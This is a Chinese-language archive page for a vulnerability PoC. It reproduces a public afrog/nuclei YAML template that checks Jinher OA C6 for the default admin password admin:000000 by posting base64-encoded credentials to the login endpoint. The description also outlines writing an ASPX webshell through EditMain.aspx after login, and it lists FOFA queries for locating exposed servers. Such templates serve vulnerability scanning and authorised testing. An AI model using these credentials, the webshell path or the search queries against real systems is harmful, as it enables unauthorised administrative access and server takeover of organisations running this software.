---
title: 'jinher-oa-default-login: Jinher oa C6 Default Password'
cve: ''
severity: 高危
type: ''
vendor: jinher
product: Jinher oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/jinher-oa-default-login.yaml
biupoc_url: https://poc.biu.life/ti/qNaNFxTL0p9jdT-eEvn5nhM6w8oxo4efDRK85uziT2nYlqWTJFUNdRCZ7X-Ix21vBZ6RfG_rE32AeY1UAkfB_y0x9bqvtg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jinher-oa-default-login.yaml
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%20C6%20%E7%AE%A1%E7%90%86%E5%91%98%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4.md
- https://www.cisa.gov/news-events/bulletins/sb25-195
- https://github.com/projectdiscovery/nuclei-templates
- https://vuldb.com/vuln/322333
- https://cve.yack.one/products/jinher:jinher-oa-c6
---

# jinher-oa-default-login: Jinher oa C6 Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qNaNFxTL0p9jdT-eEvn5nhM6w8oxo4efDRK85uziT2nYlqWTJFUNdRCZ7X-Ix21vBZ6RfG_rE32AeY1UAkfB_y0x9bqvtg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jinher oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jinher-OA C6 default administrator account credential.使用弱密码登录，admin:000000。访问写入大马路径，写入aspx大马->点击保存，写入大马：/C6/JHSoft.Web.Portal/EditMain.aspx?id=1.aspxfofa: app="金和网络-金和OA"fofa: body="src=\"/c6/WebResource.axd"

## PoC

```yaml
id: jinher-oa-default-login

info:
  name: Jinher oa C6 Default Password
  author: ritikchaddha
  severity: high
  description: |-
    Jinher-OA C6 default administrator account credential.
    使用弱密码登录，admin:000000。访问写入大马路径，写入aspx大马->点击保存，写入大马：
    /C6/JHSoft.Web.Portal/EditMain.aspx?id=1.aspx
    fofa: app="金和网络-金和OA" 
    fofa: body="src=\"/c6/WebResource.axd"
  reference:
    - https://github.com/nu0l/poc-wiki/blob/main/%E9%87%91%E5%92%8COA-C6-default-password.md
    - https://mp.weixin.qq.com/s/ZMJ1XdxThyKNvjvg4Ey90Q
  tags: jinher,default-login
  created: 2023/06/24

set:
  base64user: "base64('admin')"
  base64pass: "base64('000000')"
rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.login/AjaxForLogin.aspx
      body: |
        type=login&loginCode={{base64user}}&pwd={{base64pass}}&
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'\xcf\xb5\xcd\xb3\xb9\xdc\xc0\xed\xd4\xb1\x7c') && 
      response.body.bcontains(b'\xc4\xfa\xba\xc3\x7c\x7c\x7c') && 
      response.raw_header.bcontains(b'SessionIDAdmin=')
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-oa-default-login-jinher-oa-c6-default-password.yaml`](../../pocs/2025/2025_jinher-oa-default-login-jinher-oa-c6-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/jinher-oa-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/jinher-oa-default-login.yaml
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%20C6%20%E7%AE%A1%E7%90%86%E5%91%98%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4.md
- https://www.cisa.gov/news-events/bulletins/sb25-195
- https://github.com/projectdiscovery/nuclei-templates
- https://vuldb.com/vuln/322333
- https://cve.yack.one/products/jinher:jinher-oa-c6
